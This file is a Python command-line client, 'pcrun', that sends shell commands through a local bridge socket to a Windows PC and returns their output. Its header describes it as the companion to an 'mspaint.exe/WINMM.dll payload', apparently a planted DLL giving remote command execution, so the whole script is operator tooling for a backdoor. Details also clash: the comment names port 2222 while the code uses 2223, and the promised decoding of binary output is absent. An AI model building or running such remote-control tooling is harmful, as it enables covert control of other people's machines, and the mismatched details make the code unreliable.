#!/usr/bin/env python3
# pcrun - send one command to the Windows PC through the pcbridge helper and
#         print its output.  Companion to the mspaint.exe/WINMM.dll payload.
#
# The pcbridge daemon connects on 127.0.0.1:2222.
#
# Protocol (raw, no base64):
#   phone -> PC : "<command>\n"
#   PC -> phone : "CAND:mspaint_winmm:<stdout>\n--stderr--\n<stderr>\n"
#
# Usage:
#   pcrun "command"                           print text output
#   pcrun -o out.bin "command"                save decoded binary output
#   pcrun -h                                  show this help
#
# The PC-side DLL caps every command at 30 s; this client waits at most 35 s.
import socket
import sys

HOST = '127.0.0.1'
PORT = 2223
MARK = b'CAND:mspaint_winmm:'


def usage():
    with open(sys.argv[0]) as f:
        for line in f.readlines()[1:]:
            stripped = line.lstrip()
            if stripped.startswith('#'):
                text = stripped[1:].lstrip()
                if text:
                    print(text)
            else:
                break


def main():
    args = sys.argv[1:]
    out = None
    cmd = None
    i = 0
    while i < len(args):
        a = args[i]
        if a in ('-h', '--help'):
            usage()
            return 0
        elif a == '-o':
            i += 1
            if i >= len(args):
                sys.stderr.write('pcrun: -o needs a file\n')
                return 64
            out = args[i]
        elif a in ('-l', '-p', '-t'):
            if a == '-t':
                i += 1
            sys.stderr.write('pcrun: option ' + a +
                             ' is not supported by the pcbridge transport\n')
            return 64
        else:
            cmd = a
        i += 1
    if cmd is None:
        sys.stderr.write('pcrun: missing command\n')
        return 64

    buf = b''
    try:
        s = socket.create_connection((HOST, PORT), timeout=5)
        s.settimeout(35)
        s.sendall(cmd.encode('utf-8') + b'\n')
        while not buf.endswith(b'\n') and len(buf) < 16_000_000:
            part = s.recv(65536)
            if not part:
                break
            buf += part
        s.close()
    except Exception as e:
        sys.stderr.write('pcrun: bridge: ' + str(e) + '\n')
        return 64

    reply = buf.decode('utf-8', 'replace').rstrip('\n')
    # strip trailing \r if present
    reply = reply.rstrip('\r')
    if not reply:
        sys.stderr.write('pcrun: no reply from bridge\n')
        return 64

    data = reply.encode('utf-8', 'replace')

    if data.startswith(MARK):
        data = data[len(MARK):]

    # error check
    if data.startswith(b'ERROR:'):
        err = data.decode('utf-8', 'replace').strip()
        sys.stderr.write('pcrun: ' + err + '\n')
        return 64

    if b'\n--stderr--\n' in data:
        data = data.split(b'\n--stderr--\n', 1)[0]

    if out:
        try:
            with open(out, 'wb') as f:
                f.write(data)
        except OSError as e:
            sys.stderr.write('pcrun: write ' + out + ': ' + str(e) + '\n')
            return 64
    else:
        sys.stdout.write(data.decode('utf-8', 'replace'))
    return 0


if __name__ == '__main__':
    sys.exit(main())
